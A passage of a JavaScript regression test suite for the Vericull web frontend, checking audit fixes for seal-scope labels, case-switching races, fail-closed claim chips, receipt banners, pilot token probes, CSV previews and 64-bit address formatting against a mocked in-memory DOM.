// SPDX-License-Identifier: MIT OR Apache-2.0
// Copyright (c) 2026 RISCON Co., Ltd. and Vericull Contributors
//
// Regression tests for the frontend and tooling findings V3-2 .. V3-10 of the Review audit.
// Pure helpers are taken from the shipped scripts between `// <review-pure name="...">` markers and
// run here as they are. The page scripts (verifier.js, suite.js, pilot.js) are also run whole
// against a small in-memory DOM built from the rendered pages, so the race fixes are exercised
// through the same event handlers a visitor triggers.
import assert from "node:assert/strict";
import { createHash } from "node:crypto";
import { copyFileSync, existsSync, mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { test } from "node:test";
import { fileURLToPath, pathToFileURL } from "node:url";

const SITE = fileURLToPath(new URL("..", import.meta.url));
// VERICULL_SCRIPTS_DIR lets the page-script tests run against another copy of public/scripts (for
// example the pre-fix sources, to see these tests fail there).
const SCRIPTS = process.env.VERICULL_SCRIPTS_DIR || join(SITE, "public/scripts");
const read = (path) => readFileSync(join(SITE, path), "utf8");
const DASHES = /[\u2013\u2014]/;

// ---------------------------------------------------------------------------------------------
// Pure helper extraction
// ---------------------------------------------------------------------------------------------
function pureBlock(path, name) {
  const source = readFileSync(path, "utf8");
  const match = new RegExp(`// <review-pure name="${name}">\\n([\\s\\S]*?)\\n[ \\t]*// </review-pure>`).exec(source);
  assert.ok(match, `${path}: review-pure block ${name} is present`);
  return match[1];
}

function loadPure(path, names, globals = {}) {
  const code = names.map((name) => pureBlock(path, name)).join("\n");
  const keys = Object.keys(globals);
  // eslint-disable-next-line no-new-func
  return new Function(...keys, `"use strict";\n${code}\nreturn { ${names.join(", ")} };`)(...keys.map((key) => globals[key]));
}

// ---------------------------------------------------------------------------------------------
// A small in-memory DOM: enough of the API the page scripts use, nothing more.
// ---------------------------------------------------------------------------------------------
const camel = (name) => name.replace(/-([a-z])/g, (_, ch) => ch.toUpperCase());

class FakeText {
  constructor(text) {
    this.nodeType = 3;
    this.textContent = String(text);
    this.parentNode = null;
  }
}

class FakeClassList {
  constructor() {
    this.set = new Set();
  }
  add(...names) {
    for (const name of names) this.set.add(name);
  }
  remove(...names) {
    for (const name of names) this.set.delete(name);
  }
  toggle(name, force) {
    const on = force === undefined ? !this.set.has(name) : Boolean(force);
    if (on) this.set.add(name);
    else this.set.delete(name);
    return on;
  }
  contains(name) {
    return this.set.has(name);
  }
}

class FakeElement {
  constructor(doc, tag) {
    this.ownerDocument = doc;
    this.nodeType = 1;
    this.tagName = String(tag).toUpperCase();
    this.children = [];
    this.parentNode = null;
    this.attrs = new Map();
    this.dataset = {};
    this.classList = new FakeClassList();
    this.style = {};
    this.listeners = new Map();
    this.ownText = "";
    this.value = "";
    this.disabled = false;
    this.hidden = false;
    this.tabIndex = 0;
    this.onclick = null;
  }
  get className() {
    return [...this.classList.set].join(" ");
  }
  set className(value) {
    this.classList.set = new Set(String(value).split(/\s+/).filter(Boolean));
  }
  get id() {
    return this.attrs.get("id") || "";
  }
  set id(value) {
    this.setAttribute("id", value);
  }
  get offsetWidth() {
    return 0;
  }
  get isConnected() {
    return true;
  }
  setAttribute(name, value) {
    const text = String(value);
    if (name.startsWith("data-")) {
      this.dataset[camel(name.slice(5))] = text;
      return;
    }
    if (name === "class") {
      this.className = text;
      return;
    }
    this.attrs.set(name, text);
    if (name === "id") this.ownerDocument.ids.set(text, this);
  }
  getAttribute(name) {
    if (name.startsWith("data-")) {
      const value = this.dataset[camel(name.slice(5))];
      return value === undefined ? null : String(value);
    }
    if (name === "class") return this.className;
    return this.attrs.has(name) ? this.attrs.get(name) : null;
  }
  hasAttribute(name) {
    return this.getAttribute(name) !== null;
  }
  replaceChildren(...nodes) {
    this.textContent = "";
    this.append(...nodes);
  }
  removeAttribute(name) {
    if (name.startsWith("data-")) delete this.dataset[camel(name.slice(5))];
    else this.attrs.delete(name);
  }
  get textContent() {
    return this.ownText + this.children.map((child) => child.textContent).join("");
  }
  set textContent(value) {
    for (const child of this.children) child.parentNode = null;
    this.children = [];
    this.ownText = value === null || value === undefined ? "" : String(value);
  }
  append(...nodes) {
    for (const node of nodes) {
      const child = typeof node === "string" ? new FakeText(node) : node;
      if (child.parentNode) child.parentNode.children = child.parentNode.children.filter((c) => c !== child);
      child.parentNode = this;
      this.children.push(child);
    }
  }
  appendChild(node) {
    this.append(node);
    return node;
  }
  after(node) {
    const parent = this.parentNode;
    assert.ok(parent, "after() needs a parent");
    if (node.parentNode) node.parentNode.children = node.parentNode.children.filter((c) => c !== node);
    node.parentNode = parent;
    parent.children.splice(parent.children.indexOf(this) + 1, 0, node);
  }
  remove() {
    if (this.parentNode) this.parentNode.children = this.parentNode.children.filter((c) => c !== this);
    this.parentNode = null;
  }
  focus() {}
  click() {
    this.dispatch("click");
  }
  scrollIntoView() {}
  closest() {
    return null;
  }
  addEventListener(type, handler) {
    if (!this.listeners.has(type)) this.listeners.set(type, []);
    this.listeners.get(type).push(handler);
  }
  dispatch(type, extra = {}) {
    const event = { type, target: this, defaultPrevented: false, preventDefault() { this.defaultPrevented = true; }, ...extra };
    if (type === "click" && typeof this.onclick === "function") this.onclick(event);
    for (const handler of this.listeners.get(type) || []) handler(event);
    return event;
  }
  *descendants() {
    for (const child of this.children) {
      if (child.nodeType !== 1) continue;
      yield child;
      yield* child.descendants();
    }
  }
  matches(selector) {
    const parsed = /^([a-z]+)?(?:\.([\w-]+))?(?:\[([\w-]+)(?:="([^"]*)")?\])?$/i.exec(selector.trim());
    assert.ok(parsed, `selector supported by the test DOM: ${selector}`);
    const [, tag, cls, attr, value] = parsed;
    if (tag && this.tagName !== tag.toUpperCase()) return false;
    if (cls && !this.classList.contains(cls)) return false;
    if (attr) {
      const actual = this.getAttribute(attr);
      if (actual === null) return false;
      if (value !== undefined && actual !== value) return false;
    }
    return true;
  }
  querySelectorAll(selector) {
    return [...this.descendants()].filter((el) => el.matches(selector));
  }
  querySelector(selector) {
    return this.querySelectorAll(selector)[0] || null;
  }
}

function fakeDocument(html, lang) {
  const doc = { ids: new Map() };
  doc.createElement = (tag) => new FakeElement(doc, tag);
  doc.createTextNode = (text) => new FakeText(text);
  doc.body = new FakeElement(doc, "body");
  doc.documentElement = new FakeElement(doc, "html");
  doc.documentElement.lang = lang;
  doc.getElementById = (id) => doc.ids.get(id) || null;
  doc.querySelectorAll = (selector) => doc.body.querySelectorAll(selector);
  doc.addEventListener = () => {};
  const blocks = new Map();
  for (const match of html.matchAll(/<script type="application\/json" id="([^"]+)">([\s\S]*?)<\/script>/g)) blocks.set(match[1], match[2]);
  for (const match of html.matchAll(/<([a-z][a-z0-9]*)\b([^>]*?)\sid="([^"]+)"([^>]*)>/gi)) {
    const [, tag, before, id, after] = match;
    if (doc.ids.has(id)) continue;
    const el = doc.createElement(tag);
    el.setAttribute("id", id);
    if (/\shidden(?:[\s=>]|$)/.test(` ${before} ${after}`)) el.hidden = true;
    if (/\sdisabled(?:[\s=>]|$)/.test(` ${before} ${after}`)) el.disabled = true;
    if (blocks.has(id)) el.ownText = blocks.get(id);
    doc.body.append(el);
  }
  return doc;
}

function installPage(page, lang, fetchImpl, htmlTransform = (text) => text) {
  const html = htmlTransform(read(page));
  const doc = fakeDocument(html, lang);
  const location = { origin: "https://vericull.test", href: "https://vericull.test/", search: "", hash: "", reload() {} };
  globalThis.document = doc;
  globalThis.window = { location, addEventListener() {}, setTimeout, clearTimeout, getSelection: () => null };
  globalThis.history = { replaceState(_s, _t, url) { location.hash = String(url); } };
  globalThis.fetch = fetchImpl;
  return { doc, html };
}

function jsonBlock(html, id) {
  const match = new RegExp(`<script type="application/json" id="${id}">([\\s\\S]*?)</script>`).exec(html);
  assert.ok(match, `${id} block is present`);
  return JSON.parse(match[1]);
}

const loaded = [];
async function importPageScript(name, extra = []) {
  const dir = mkdtempSync(join(tmpdir(), "vericull-review-"));
  loaded.push(dir);
  for (const file of [name, ...extra]) copyFileSync(join(SCRIPTS, file), join(dir, file));
  await import(pathToFileURL(join(dir, name)).href);
}
test.after(() => {
  for (const dir of loaded) rmSync(dir, { recursive: true, force: true });
});

async function settle(condition, label, ms = 8000) {
  const started = Date.now();
  while (!condition()) {
    if (Date.now() - started > ms) throw new Error(`timed out waiting for: ${label}`);
    await new Promise((resolve) => setTimeout(resolve, 5));
  }
}

const jsonResponse = (body, status = 200) => ({ ok: status >= 200 && status < 300, status, json: async () => structuredClone(body), text: async () => JSON.stringify(body) });
const bundle = () => JSON.parse(read("public/data/forensic-dossiers.json"));

// ---------------------------------------------------------------------------------------------
// V3-5: chip pass/fail strictly from claim_satisfied / claim_span_invalid
// ---------------------------------------------------------------------------------------------
const verifierPath = join(SCRIPTS, "verifier.js");

test("V3-5 claimChipState: an invalid span is never a pass, even with offset -1 on an absence claim", () => {
  const { claimChipState } = loadPure(verifierPath, ["claimChipState"]);
  const res = { matched_offsets: [-1, 12, -1, -1], claim_satisfied: [false, true, true, false], claim_span_invalid: [true, false, true, false] };
  assert.deepEqual(claimChipState(res, 0), { ok: false, state: "span-invalid" });
  assert.deepEqual(claimChipState(res, 1), { ok: true, state: "pass" });
  // Inconsistent input (satisfied and invalid at once) still fails closed.
  assert.deepEqual(claimChipState(res, 2), { ok: false, state: "span-invalid" });
  assert.deepEqual(claimChipState(res, 3), { ok: false, state: "fail" });
  // No per-claim arrays (an old result shape, or a missing entry): not checked, never passed.
  assert.deepEqual(claimChipState({ matched_offsets: [-1] }, 0), { ok: false, state: "unknown" });
  assert.deepEqual(claimChipState({ claim_satisfied: [1] }, 0), { ok: false, state: "unknown" });
  assert.deepEqual(claimChipState(null, 0), { ok: false, state: "unknown" });
});

test("V3-5 claimArrays and rtlChipText: fail-closed fallbacks and an explicit invalid-span label", () => {
  const { claimArrays, claimChipState, rtlChipText } = loadPure(verifierPath, ["claimArrays", "claimChipState", "rtlChipText"]);
  const fromResults = claimArrays({ claimResults: [{ satisfied: true }, { satisfied: true, span_invalid: true }, { satisfied: "yes" }] });
  assert.deepEqual(fromResults, { claim_satisfied: [true, false, false], claim_span_invalid: [false, true, false] });
  assert.deepEqual(claimArrays({ claim_satisfied: [true], claim_span_invalid: [false], claimResults: [{ satisfied: false }] }), { claim_satisfied: [true], claim_span_invalid: [false] });
  const S = { claimSpanInvalid: "INVALID", claimNotChecked: "UNCHECKED", rtlPassShadow: "PS {pos}", rtlPassAbsent: "PA", rtlPassAt: "P@{pos}", rtlFailMasked: "FM {pos}", rtlFailActive: "FA" };
  const absent = { must_be_absent: 1 };
  assert.equal(rtlChipText(S, absent, claimChipState({ claim_satisfied: [false], claim_span_invalid: [true] }, 0), -1, -1), "INVALID");
  assert.equal(rtlChipText(S, absent, claimChipState({}, 0), -1, -1), "UNCHECKED");
  assert.equal(rtlChipText(S, absent, claimChipState({ claim_satisfied: [true], claim_span_invalid: [false] }, 0), -1, 7), "PS 7");
  assert.equal(rtlChipText(S, { must_be_absent: 0 }, claimChipState({ claim_satisfied: [true], claim_span_invalid: [false] }, 0), 42, -1), "P@42");
  assert.equal(rtlChipText(S, absent, claimChipState({ claim_satisfied: [false], claim_span_invalid: [false] }, 0), 3, -1), "FA");
});

test("V3-5 verifier.js no longer infers a pass from matched === -1", () => {
  const source = readFileSync(verifierPath, "utf8");
  assert.equal(/matched\s*===\s*-1/.test(source), false);
  // R5-6: the chips come from the module-scoped sweep the prover itself reports, not from a
  // second whole-file sweep of the same source.
  assert.ok(source.includes("rtlScopedSweep(preset.payload)"));
  assert.equal(source.includes("sweepNeedlesAhoCorasick(preset.payload.rtl_source"), false);
  for (const html of [read("public/index.html"), read("public/ko/index.html")]) {
    const strings = jsonBlock(html, "vc-strings");
    assert.ok(strings.claimSpanInvalid && strings.claimNotChecked);
    assert.equal(DASHES.test(strings.claimSpanInvalid + strings.claimNotChecked), false);
  }
});

// ---------------------------------------------------------------------------------------------
// The home page workbench (verifier.js) run against the rendered page: V3-2, V3-3, V3-5
// ---------------------------------------------------------------------------------------------
async function bootVerifier(lang = "en", mutate = (doc) => doc, htmlTransform = undefined, apiImpl = null) {
  const data = mutate(bundle());
  const page = lang === "ko" ? "public/ko/index.html" : "public/index.html";
  const { doc, html } = installPage(page, lang, async (url, init) => {
    if (String(url).startsWith("/data/forensic-dossiers.json")) return jsonResponse(data);
    if (apiImpl) return apiImpl(String(url), init);
    throw new TypeError("network disabled in tests");
  }, htmlTransform);
  await importPageScript("verifier.js", ["verifier-core.js"]);
  const $ = (id) => doc.getElementById(id);
  await settle(() => $("wb-seal-callout").textContent && $("wb-claims").children.length > 0 && $("wb-bundle-status").textContent, "first case rendered");
  return { doc, $, data, strings: jsonBlock(html, "vc-strings") };
}

test("V3-2 EN: title, summary and claim notes are labelled unsigned beside the seal and its scope", async () => {
  const { $, strings } = await bootVerifier("en", (doc) => {
    doc.dossiers[0].title_en = "Editorial headline outside the seal";
    doc.dossiers[0].summary_en = "Editorial summary outside the seal";
    doc.dossiers[0].claims[0].note_en = "Editorial note outside the signed claim";
    return doc;
  });
  for (const key of ["editorialScope", "sealScope", "claimNoteLabel"]) {
    assert.ok(strings[key], `vc-strings.${key}`);
    assert.equal(DASHES.test(strings[key]), false, `${key} has no em or en dash`);
  }
  assert.match(strings.editorialScope, /unsigned/i);
  assert.match(strings.editorialScope, /VCVD-v4/);
  assert.match(strings.sealScope, /not signed/);
  assert.equal($("wb-editorial-scope").textContent, strings.editorialScope);
  assert.equal($("wb-case-title").dataset.sealScope, "unsigned");
  assert.equal($("wb-case-summary").dataset.sealScope, "unsigned");
  assert.ok($("wb-seal-callout").textContent.includes(strings.sealIntactTitle), "editing unsigned narrative leaves the VCVD seal intact");
  assert.ok($("wb-seal-callout").textContent.includes(strings.sealScope), "the seal banner states its scope");
  const notes = $("wb-claims").querySelectorAll("p.claim-note").filter((note) => note.textContent);
  assert.equal(notes.length, 1);
  assert.equal(notes[0].dataset.sealScope, "unsigned");
  assert.equal(notes[0].textContent, `${strings.claimNoteLabel}: Editorial note outside the signed claim`);
});

test("V3-2 KO: the same unsigned labels in Korean", async () => {
  const { $, strings } = await bootVerifier("ko", (doc) => {
    doc.dossiers[0].claims[0].note_ko = "서명 범위 밖의 편집 설명";
    return doc;
  });
  assert.match(strings.editorialScope, /서명되지 않은/);
  assert.match(strings.sealScope, /서명되지 않았습니다/);
  assert.equal(strings.claimNoteLabel, "미서명 설명");
  assert.equal($("wb-editorial-scope").textContent, strings.editorialScope);
  assert.ok($("wb-seal-callout").textContent.includes(strings.sealIntactTitle));
  assert.ok($("wb-seal-callout").textContent.includes(strings.sealScope));
  const note = $("wb-claims").querySelectorAll("p.claim-note").find((p) => p.textContent);
  assert.ok(note);
  assert.equal(note.dataset.sealScope, "unsigned");
  assert.equal(note.textContent, "미서명 설명: 서명 범위 밖의 편집 설명");
});

test("V3-3: switching cases binds the editor at once; an edit during verification goes to the case on screen only", async () => {
  const { $, data } = await bootVerifier("en");
  const tabs = $("wb-queue-list").children;
  const source = $("wb-source");
  const [caseA, caseB] = data.dossiers;
  assert.equal(source.value, caseA.source_snippet);
  const staleInputs = $("wb-claims").querySelectorAll("input");

  tabs[1].click();
  // Synchronously, before any hashing or signature check has finished.
  assert.equal(source.value, caseB.source_snippet, "editor shows case B immediately");
  assert.equal(source.dataset.boundCaseId, caseB.case_id);
  assert.ok(staleInputs.length > 0 && staleInputs.every((input) => input.disabled), "case A claim fields are locked");
  const typed = `${caseB.source_snippet}\n// typed while case B was being verified`;
  source.value = typed;
  source.dispatch("input");

  await settle(() => $("wb-file-path").textContent === caseB.file_path, "case B painted");
  await new Promise((resolve) => setTimeout(resolve, 50));
  assert.equal(source.value, typed, "the edit survives the end of verification");

  tabs[0].click();
  assert.equal(source.value, caseA.source_snippet, "case A was not overwritten");
  await settle(() => $("wb-file-path").textContent === caseA.file_path, "case A painted");
  tabs[1].click();
  assert.equal(source.value, typed, "case B kept the edit");
  await settle(() => $("wb-file-path").textContent === caseB.file_path, "case B painted again");
});

test("V3-5 dossier chips: a claim whose span starts past the end of the source shows the invalid-span label", async () => {
  const { $, strings } = await bootVerifier("en", (doc) => {
    const rec = doc.dossiers[0];
    rec.claims[rec.claims.length - 1] = { ...rec.claims[rec.claims.length - 1], must_be_absent: 1, span_start: rec.source_snippet.length + 500, span_end: 0 };
    return doc;
  });
  const rows = $("wb-claims").querySelectorAll("[data-claim-idx]");
  const last = rows[rows.length - 1];
  const status = last.querySelector('[data-role="claim-status"]');
  assert.ok(last.classList.contains("is-failed"));
  assert.equal(status.className, "claim-fail");
  assert.equal(status.textContent, strings.claimSpanInvalid);
});

test("V3-5 RTL chips: an absence claim with a span past EOF is a failed chip, matching INVARIANT_VIOLATION", async () => {
  const { $, strings } = await bootVerifier("en", (doc) => {
    const claims = doc.rtl_presets[0].payload.invariant_claims;
    const idx = claims.findIndex((claim) => claim.must_be_absent === 1);
    claims[idx] = { ...claims[idx], span_start: doc.rtl_presets[0].payload.rtl_source.length + 100, span_end: 0 };
    return doc;
  });
  $("wb-rtl-tab").click();
  await settle(() => $("wb-rtl-claims").children.length > 0 && $("wb-rtl-status").textContent, "RTL tab rendered");
  assert.match($("wb-rtl-status").textContent, /INVARIANT_VIOLATION/);
  const chips = $("wb-rtl-claims").children;
  const invalid = chips.find((chip) => chip.textContent.includes(strings.claimSpanInvalid));
  assert.ok(invalid, "a chip carries the invalid-span label");
  assert.ok(invalid.classList.contains("is-failed"));
  assert.equal(invalid.querySelector(".claim-fail").textContent, strings.claimSpanInvalid);
  assert.equal(chips.filter((chip) => chip.textContent.includes(strings.rtlPassAbsent)).length, 0, "no absence chip reads as passed");
});

// ---------------------------------------------------------------------------------------------
// V3-4: the Suite receipt banner goes to pending synchronously
// ---------------------------------------------------------------------------------------------
test("V3-4 markReceiptPending clears a verified banner without leaving the broken or verified look", () => {
  const { markReceiptPending } = loadPure(join(SCRIPTS, "suite.js"), ["markReceiptPending"]);
  const doc = fakeDocument("", "en");
  const banner = doc.createElement("div");
  banner.textContent = "ED25519 RECEIPT VERIFIED";
  banner.dataset.receiptState = "verified";
  markReceiptPending(banner, "PENDING");
  assert.equal(banner.textContent, "PENDING");
  assert.equal(banner.dataset.receiptState, "pending");
  assert.equal(banner.getAttribute("aria-busy"), "true");
  assert.equal(banner.classList.contains("is-broken"), false);
  markReceiptPending(null, "x");
});

test("V3-4 Suite: editing, resetting and switching services clear the verified banner before anything is awaited", async () => {
  const data = bundle();
  const { doc, html } = installPage("public/suite/index.html", "en", async (url) => {
    if (String(url).startsWith("/data/forensic-dossiers.json")) return jsonResponse(data);
    throw new TypeError("network disabled in tests");
  });
  const meta = jsonBlock(html, "vc-suite-meta");
  assert.ok(meta.receiptPending && !DASHES.test(meta.receiptPending));
  assert.ok(jsonBlock(read("public/ko/suite/index.html"), "vc-suite-meta").receiptPending.includes("영수증 확인 중"));
  await importPageScript("suite.js", ["verifier-core.js"]);
  const banner = doc.getElementById("suite-receipt-banner");
  const input = doc.getElementById("suite-json-input");
  await settle(() => banner.dataset.receiptState === "verified", "preset receipt verified");

  const parsed = JSON.parse(input.value);
  parsed.decision_events[0].event_id = "Review-EDITED-EVENT";
  input.value = JSON.stringify(parsed, null, 2);
  input.dispatch("input");
  assert.equal(banner.dataset.receiptState, "pending", "synchronously pending after an edit");
  assert.equal(banner.textContent, meta.receiptPending);
  assert.equal(banner.textContent.includes(meta.verifiedPrefix), false);
  await settle(() => banner.dataset.receiptState !== "pending", "edit evaluated");
  assert.equal(banner.dataset.receiptState, "unsigned");

  doc.getElementById("suite-reset-btn").click();
  assert.equal(banner.dataset.receiptState, "pending", "synchronously pending after a reset");
  await settle(() => banner.dataset.receiptState === "verified", "reset preset verified again");

  doc.getElementById("suite-tab-list").children[1].click();
  assert.equal(banner.dataset.receiptState, "pending", "synchronously pending after a service switch");
  await settle(() => banner.dataset.receiptState !== "pending", "switched service evaluated");
});

// ---------------------------------------------------------------------------------------------
// R4-11: the Edge issues receipt IDs as rcpt_ + 24 hex; the page accepts only that format. The
// mock derives one valid ID per bearer token so each probe's receipt stays distinguishable.
const pilotReceiptId = (auth) =>
  "rcpt_" + Buffer.from(String(auth)).toString("hex").padEnd(24, "0").slice(-24);

// V3-6: pilot token probe answers for the token it started with
// ---------------------------------------------------------------------------------------------
test("V3-6 createProbeGuard: a newer probe or a new token makes an older ticket stale", () => {
  const { createProbeGuard } = loadPure(join(SCRIPTS, "pilot.js"), ["createProbeGuard"]);
  const guard = createProbeGuard();
  const a = guard.begin("vc_oss_tokA.0a");
  assert.equal(guard.isCurrent(a, "vc_oss_tokA.0a"), true);
  assert.equal(guard.isCurrent(a, "vc_oss_tokB.0b"), false, "token changed");
  guard.invalidate();
  assert.equal(guard.isCurrent(a, "vc_oss_tokA.0a"), false, "token issuance invalidates");
  const b = guard.begin("vc_oss_tokA.0a");
  const c = guard.begin("vc_oss_tokA.0a");
  assert.equal(guard.isCurrent(b, "vc_oss_tokA.0a"), false, "newer probe wins");
  assert.equal(guard.isCurrent(c, "vc_oss_tokA.0a"), true);
  assert.equal(guard.isCurrent(null, "vc_oss_tokA.0a"), false);
});

function deferred() {
  let resolve;
  const promise = new Promise((r) => { resolve = r; });
  return { promise, resolve };
}

test("V3-6 pilot: a probe overtaken by a new token writes nothing, and every call of a probe uses its own token", async () => {
  const calls = [];
  const pending = [];
  const tokens = ["vc_oss_tokA.0a", "vc_oss_tokB.0b"];
  const tokenData = (token, n) => ({ token, token_id: `id-${token}`, quota_remaining: n, quota_total: 100, calls_used: 100 - n, expires_at: "2027-01-01T00:00:00Z", verify_public_key_hex: "418f3ba915d9efa93729d6db323f307b65ffdf476c7228247320542a2b17e03e" });
  const { doc } = installPage("public/pilot/index.html", "en", async (url, init = {}) => {
    const auth = init.headers && init.headers.authorization;
    calls.push({ url: String(url), auth });
    if (url === "/api/v1/tokens/issue") return jsonResponse(tokenData(tokens.shift(), 100));
    const gate = deferred();
    pending.push({ url: String(url), auth, gate });
    await gate.promise;
    if (url === "/api/v1/adjudicate") return jsonResponse({ dossier: { verdict_code: "V", provenance_seal_hash: auth }, receipt_url: `/api/v1/receipts/${pilotReceiptId(auth)}`, receipt_id: pilotReceiptId(auth), persisted: true });
    if (url === "/api/v1/tokens/inspect") return jsonResponse(tokenData(auth.slice(7), 42));
    return jsonResponse({ ok: true });
  });
  globalThis.URL.createObjectURL = () => "blob:review";
  globalThis.URL.revokeObjectURL = () => {};
  await importPageScript("pilot.js", ["verifier-core.js"]);
  const $ = (id) => doc.getElementById(id);
  const form = $("token-form");
  const testBtn = $("token-test-btn");
  const testBox = $("token-test-box");
  const summary = $("token-test-summary");

  form.dispatch("submit");
  await settle(() => $("token-value").textContent === "vc_oss_tokA.0a", "token A issued");
  testBtn.dispatch("click");
  await settle(() => pending.length === 1, "probe A adjudication sent");
  assert.equal(pending[0].auth, "Bearer vc_oss_tokA.0a");

  form.dispatch("submit");
  await settle(() => $("token-value").textContent === "vc_oss_tokB.0b", "token B issued while probe A is out");
  pending[0].gate.resolve();
  await settle(() => calls.length >= 3 || pending.length > 1, "probe A continues or stops");
  await new Promise((resolve) => setTimeout(resolve, 30));
  // Probe A stopped after its adjudication: no quota lookup with any token, nothing written.
  assert.equal(calls.filter((call) => call.url === "/api/v1/tokens/inspect").length, 0);
  assert.equal(testBox.hidden, true, "probe A's result box was not shown under token B");
  assert.equal(summary.textContent.includes("vc_oss_tokA.0a"), false);
  assert.match($("token-meta").textContent, /id-vc_oss_tokB.0b/);
  assert.equal(testBtn.disabled, false, "the probe button is usable again");

  // A probe under token B uses token B for adjudication, quota and the receipt download.
  testBtn.dispatch("click");
  await settle(() => pending.length === 2, "probe B adjudication sent");
  pending[1].gate.resolve();
  await settle(() => pending.length === 3, "probe B quota lookup sent");
  pending[2].gate.resolve();
  await settle(() => testBox.hidden === false, "probe B shown");
  assert.deepEqual(pending.map((p) => p.auth), ["Bearer vc_oss_tokA.0a", "Bearer vc_oss_tokB.0b", "Bearer vc_oss_tokB.0b"]);
  assert.match(summary.textContent, /Bearer vc_oss_tokB.0b/);
  $("token-receipt-link").dispatch("click");
  await settle(() => pending.length === 4, "receipt fetched");
  assert.equal(pending[3].auth, "Bearer vc_oss_tokB.0b");
  assert.equal(pending[3].url, `/api/v1/receipts/${pilotReceiptId("Bearer vc_oss_tokB.0b")}`);
  pending[3].gate.resolve();
});

// ---------------------------------------------------------------------------------------------
// V3-7 and V3-8: artifact viewer
// ---------------------------------------------------------------------------------------------
const viewerPath = join(SCRIPTS, "artifact-viewer.js");
const viewer = () => loadPure(viewerPath, ["parseCsvPreview", "capRowCells", "decodeArtifactText"], { MAX_TABLE_ROWS: 150, MAX_TABLE_COLS: 40 });

test("V3-7 parseCsvPreview caps cells per row even when the header is short", () => {
  const { parseCsvPreview, capRowCells } = viewer();
  const wide = Array.from({ length: 5000 }, (_, i) => `c${i}`).join(",");
  const parsed = parseCsvPreview(`a,b\n${wide}\n1,2\n`);
  assert.equal(parsed.rows.length, 3);
  assert.deepEqual(parsed.rows[0], ["a", "b"]);
  assert.equal(parsed.rows[1].length, 40, "a wide data row keeps at most MAX_TABLE_COLS cells");
  assert.equal(parsed.rows[1][39], "c39");
  assert.equal(parsed.maxCols, 5000);
  assert.equal(parsed.colsTruncated, true);
  assert.equal(parsed.omittedCells, 4960);
  assert.equal(parsed.totalRows, 2);
  assert.equal(capRowCells(Array.from({ length: 99 }, String)).length, 40);
  assert.deepEqual(capRowCells(["x"]), ["x"]);
});

test("V3-7 parseCsvPreview keeps RFC 4180 quoting, row counting and the row cap", () => {
  const { parseCsvPreview } = viewer();
  const parsed = parseCsvPreview('h1,h2\r\n"a,""b""",c\r\n\r\n"",\n""\nlast');
  assert.deepEqual(parsed.rows, [["h1", "h2"], ['a,"b"', "c"], ["", ""], ["last"]]);
  assert.equal(parsed.totalRows, 3);
  assert.equal(parsed.colsTruncated, false);
  const many = parseCsvPreview(["h", ...Array.from({ length: 400 }, (_, i) => String(i))].join("\n"));
  assert.equal(many.rows.length, 151);
  assert.equal(many.totalRows, 400);
});

test("V3-7 the table renderer caps every row independently of the header", () => {
  const source = readFileSync(viewerPath, "utf8");
  assert.ok(source.includes("var cells = capRowCells(r);"));
  assert.ok(source.includes("var colTruncated = parsed.colsTruncated;"));
  assert.equal(source.includes("rawHead.length > MAX_TABLE_COLS"), false);
});

test("V3-8 decodeArtifactText keeps a BOM, flags invalid UTF-8, and Copy no longer claims byte identity", () => {
  const { decodeArtifactText } = viewer();
  const bom = decodeArtifactText(new Uint8Array([0xef, 0xbb, 0xbf, 0x61]).buffer);
  assert.deepEqual(bom, { text: "\ufeffa", lossy: false });
  const bad = decodeArtifactText(new Uint8Array([0x61, 0xff, 0x62]).buffer);
  assert.equal(bad.lossy, true);
  assert.equal(bad.text, "a\ufffdb");
  const source = readFileSync(viewerPath, "utf8");
  assert.equal(/lossless/i.test(source), false);
  assert.ok(source.includes('"Copy text"'));
  assert.ok(source.includes("Download gives the exact bytes the SHA-256 covers."));
  assert.ok(source.includes("Not valid UTF-8: the preview and Copy contain replacement characters."));
  assert.ok(source.includes("new Blob([buf]"));
  assert.ok(source.includes("els.download.href = activeDownloadUrl;"));
});

// ---------------------------------------------------------------------------------------------
// V3-9: 64-bit addresses in Vericull Domain
// ---------------------------------------------------------------------------------------------
test("V3-9 formatAddress formats 64-bit addresses without IEEE-754 rounding", () => {
  const { formatAddress } = loadPure(join(SCRIPTS, "domain.js"), ["formatAddress"]);
  assert.equal(formatAddress("18446744073709551615"), "0xffffffffffffffff");
  assert.equal(formatAddress("9007199254740993"), "0x20000000000001");
  assert.equal(formatAddress("0xFFFF000000000001"), "0xffff000000000001");
  assert.equal(formatAddress(18446744073709551615n), "0xffffffffffffffff");
  assert.equal(formatAddress(4294983680), "0x100004000");
  assert.equal(formatAddress(0), "0x0");
  // An unsafe Number has already been rounded: it is written out, not given a false hex value.
  assert.equal(formatAddress(2 ** 64), String(2 ** 64));
  assert.equal(formatAddress("not-an-address"), "not-an-address");
  assert.equal(formatAddress(-1), "-1");
  const source = readFileSync(join(SCRIPTS, "domain.js"), "utf8");
  assert.equal(source.includes("Number(address).toString(16)"), false);
});

const workerPath = join(SITE, "public/domainre/engine/engine-worker.mjs");
const hasDomainEngine = existsSync(join(SITE, "public/domainre/engine/manifest.json"));
const domainSkipOpt = hasDomainEngine ? {} : { skip: "optional public/domainre/ WASM bundle not installed (install via tools/install_domain_engine.py)" };

test("V3-9 engine worker keeps integers beyond 2^53 as exact decimal strings", domainSkipOpt, () => {
  const { parseJsonKeepingWideIntegers } = loadPure(workerPath, ["parseJsonKeepingWideIntegers"]);
  const text = '{"first":[4294983680,18446744073709551615,9007199254740993],"s":"18446744073709551615 \\" 99999999999999999999","f":1.5e3,"n":-9223372036854775808,"neg":-3,"z":0,"nested":{"a":[{"address":12345678901234567890}]}}';
  const parsed = parseJsonKeepingWideIntegers(text);
  assert.deepEqual(parsed.first, [4294983680, "18446744073709551615", "9007199254740993"]);
  assert.equal(parsed.s, '18446744073709551615 " 99999999999999999999');
  assert.equal(parsed.f, 1500);
  assert.equal(parsed.n, "-9223372036854775808");
  assert.equal(parsed.neg, -3);
  assert.equal(parsed.z, 0);
  assert.equal(parsed.nested.a[0].address, "12345678901234567890");
  assert.deepEqual(parseJsonKeepingWideIntegers('{"ok":true,"report":{"x":[1,2]}}'), { ok: true, report: { x: [1, 2] } });
  assert.throws(() => parseJsonKeepingWideIntegers("{bad"), SyntaxError);

  const { formatAddress } = loadPure(join(SCRIPTS, "domain.js"), ["formatAddress"]);
  assert.deepEqual(parsed.first.map(formatAddress), ["0x100004000", "0xffffffffffffffff", "0x20000000000001"]);
});

test("V3-9 engine worker uses the exact parser and its manifest lists the patched bytes", domainSkipOpt, () => {
